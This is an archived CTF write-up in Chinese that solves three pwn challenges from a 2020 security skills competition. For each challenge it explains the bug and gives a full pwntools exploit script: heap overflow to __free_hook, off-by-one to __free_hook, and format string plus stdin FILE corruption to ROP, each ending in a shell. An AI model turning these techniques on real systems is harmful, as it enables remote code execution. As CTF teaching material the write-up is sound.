---
title: 2020全国电信和互联网行业网络安全管理职业技能竞赛pwn-WP
author: nuoye
blog_name: nuoye's blog
blog_url: https://nuoye-blog.github.io/
source_url: https://nuoye-blog.github.io/2020/11/07/dfb841e2
published_at: '2020-11-07'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- ctf
- WP
- PWN
summary: PWNnoteplus漏洞点在于edit的时候如果size是小于8的话循环退出的判断永远为真，因此可以进行堆溢出。 首先填满tcache，利用unsortbin进行leak操作，然后用上面的堆溢出漏洞修改一个free状态的fd到__free_hook，修改其为onegadget地址，即可getshell。
  123456...
license: 版权归原作者所有
content_hash: sha256:c4e2b02a5b343d9301988706eec9d1cc03487cc708505adabe815e9f766790f5
---

> **原文标题**：2020全国电信和互联网行业网络安全管理职业技能竞赛pwn-WP
> **作者 / 博客**：nuoye（[nuoye's blog](https://nuoye-blog.github.io/)）
> **原文链接**：<https://nuoye-blog.github.io/2020/11/07/dfb841e2>
> **发布日期**：2020-11-07 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## PWN

### noteplus

漏洞点在于edit的时候如果size是小于8的话循环退出的判断永远为真，因此可以进行堆溢出。

![image-20201106171741833](./images/01.webp)

首先填满tcache，利用unsortbin进行leak操作，然后用上面的堆溢出漏洞修改一个free状态的fd到`__free_hook`，修改其为onegadget地址，即可getshell。

```python
from pwn import *
#context.log_level = 'debug'
p = process("./noteplus",env = {"LD_PRELOAD":"./libc-2.27.so"})
libc = ELF("./libc-2.27.so")
p = remote("121.36.245.213","23333")
#p = process("./noteplus")
def add(idx,size):
	p.recvuntil("Your choice: ")
	p.sendline("1")
	p.recvuntil("Index: ")
	p.sendline(str(idx))
	p.recvuntil("Size: ")
	p.sendline(str(size))
def free(idx):
	p.recvuntil("Your choice: ")
	p.sendline("2")
	p.recvuntil("Index: ")
	p.sendline(str(idx))
def edit(idx,data):
	p.recvuntil("Your choice: ")
	p.sendline("3")
	p.recvuntil("Index: ")
	p.sendline(str(idx))
	p.recvuntil("Content: ")
	p.send(data)
def show(idx):
	p.recvuntil("Your choice: ")
	p.sendline("4")
	p.recvuntil("Index: ")
	p.sendline(str(idx))
one = [0x4f365,0x4f3c2,0x10a45c]
for i in range(0x9):
	add(i,0xf8)
for i in range(7):
	free(0x8-i)
free(0)
for i in range(7):
	add(2+i,0xf8)
add(0,0xf8)
show(0)
p.recvuntil("Content: ")
libc.address = u64(p.recv(6)+'\x00\x00')-0x3EBCA0
print hex(libc.address)
add(0x9,0)
add(0xa,0)
add(0xb,0)
free(0xb)
free(0xa)
edit(0x9,'/bin/sh\x00'+'\x00'*0x8+p64(0x21)+p64(libc.sym['__free_hook']-8)+'\n')
print hex(libc.sym['__free_hook'])
add(0xc,0)
add(0xd,0)
edit(0xd,p64(libc.address+one[1])+'\n')
#gdb.attach(p,'b free')
free(0)
p.interactive()
```

### youchat

漏洞点在于password输入的时候存在off by one漏洞，会修改name地址的低位为\x00：

![image-20201106172154888](./images/02.webp)

首先填满tcache，利用unsortbin进行leak操作，接着利用上面的漏洞即可在存放name地址之前输入，修改name地址为`__free_hook`地址，再一次修改name即可劫持`__free_hook`。

```python
from pwn import *
p = process("./youchat",env = {"LD_PRELOAD":"./libc-2.27.so"})
libc = ELF("./libc-2.27.so")
p = remote("124.70.158.59","30023")
def add(idx,size,name,password):
	p.recvuntil("Your choice: ")
	p.sendline("1")
	p.recvuntil("Index: ")
	p.sendline(str(idx))
	p.recvuntil("How long is your user id: ")
	p.sendline(str(size))
	p.recvuntil("User name: ")
	p.send(name)
	p.recvuntil("Password: ")
	p.send(password)
def free(idx):
	p.recvuntil("Your choice: ")
	p.sendline("2")
	p.recvuntil("Index: ")
	p.sendline(str(idx))
def edit(idx,name):
	p.recvuntil("Your choice: ")
	p.sendline("3")
	p.recvuntil("Index: ")
	p.sendline(str(idx))
	p.recvuntil("New username: ")
	p.sendline(name)
def show(idx):
	p.recvuntil("Your choice: ")
	p.sendline("4")
	p.recvuntil("Index: ")
	p.sendline(str(idx))

add(0,0x100,'a','a'*0x10)#0 over write
for i in range(1,0x9):
	add(i,0xf8,'a','a')
for i in range(0x8):
	free(0x8-i)
for i in range(1,0x8):
	add(i,0xf8,'a','a')
add(8,0xf8,'a'*8,'a')
show(8)
p.recvuntil('a'*8)
libc.address = u64(p.recv(6)+'\x00\x00')-0x3EBCA0
print hex(libc.address)
show(3)
p.recvuntil("Username: ")
heap = u64(p.recv(6)+'\x00\x00')-0x12461
print hex(heap)
edit(0,p64(0)*13+p64(0x31)+p64(0)*2+p64(libc.sym['__free_hook']))
print hex(libc.sym['__free_hook'])
edit(0,p64(libc.sym['system']))
add(0xf,0xf8,'/bin/sh','a')
free(0xf)
#gdb.attach(p,'b *$rebase(0x1876)')
p.interactive()
```

### echo

攻防世界PWN的[echo_back](https://blog.csdn.net/seaaseesa/article/details/103114909)原题。

首先是leak，然后修改`_IO_buf_base`的低字节为\x00，接着利用scanf函数覆盖`_IO_buf_base`和`_IO_buf_end`成main函数的返回地址的栈地址以及偏移0x18的地址(rop长度为0x18)，接着不断写入换行符使`_IO_read_base`与`_IO_read_end`相等，然后再用scanf写入rop即可getshel。

```python
from pwn import *
p = process("./Echo")
libc = ELF("./Echo").libc
p = remote('121.36.216.253',10001)
def login(name):
	p.recvuntil("Choice >>")
	p.sendline("1")
	p.recvuntil("User name:")
	p.send(name)
def echo(size,data):
	p.recvuntil("Choice >>")
	p.sendline("2")
	p.recvuntil("Input size:")
	p.sendline(str(size))
	p.sendline(data)
def echo2(data):
	p.recvuntil("Choice >>")
	p.sendline("2")
	p.recvuntil("Input size:")
	p.send(data)
	p.sendline('')
one = [0x45226,0x4527a,0xf0364,0xf1207]
#leak
echo(7,'%21$p')
p.recvuntil("say:0x")
libc.address = int(p.recv(12),16) -0x20840
print hex(libc.address)
echo(7,'%19$p')
p.recvuntil("say:0x")
canary = int(p.recv(16),16)
print hex(canary)
echo(7,'%15$p')
p.recvuntil("say:0x")
pie = int(p.recv(12),16)-0x1107
print hex(pie)
echo(7,'%18$p')
p.recvuntil("say:0x")
stack = int(p.recv(12),16)
print hex(stack)

main_ret=stack-0xD8
libc_base = libc.address
system_addr = libc.sym['system']
binsh_addr = libc.search('/bin/sh').next()
_IO_2_1_stdin_addr = libc.sym['_IO_2_1_stdin_']
_IO_buf_base = _IO_2_1_stdin_addr + 0x8 * 7
pop_rdi = pie + 0x11b3

login(p64(_IO_buf_base)[:-1])
#gdb.attach(p,'b *$rebase(0x106D)\n b *$rebase(0x1044)')
echo(7,'%16$hhn')

payload = p64(0x83 + _IO_2_1_stdin_addr)*3 + p64(main_ret) + p64(main_ret + 0x8 * 3)
echo2(payload)

for i in range(0,len(payload)-1):
	p.recvuntil("Choice >>")
	p.sendline("2")
	p.recvuntil("Input size:")
	p.sendline('\n')

payload = p64(pop_rdi) + p64(binsh_addr) + p64(system_addr)
echo2(payload)
#getshell
p.recvuntil("Choice >>")
p.sendline('3')
p.interactive()
```
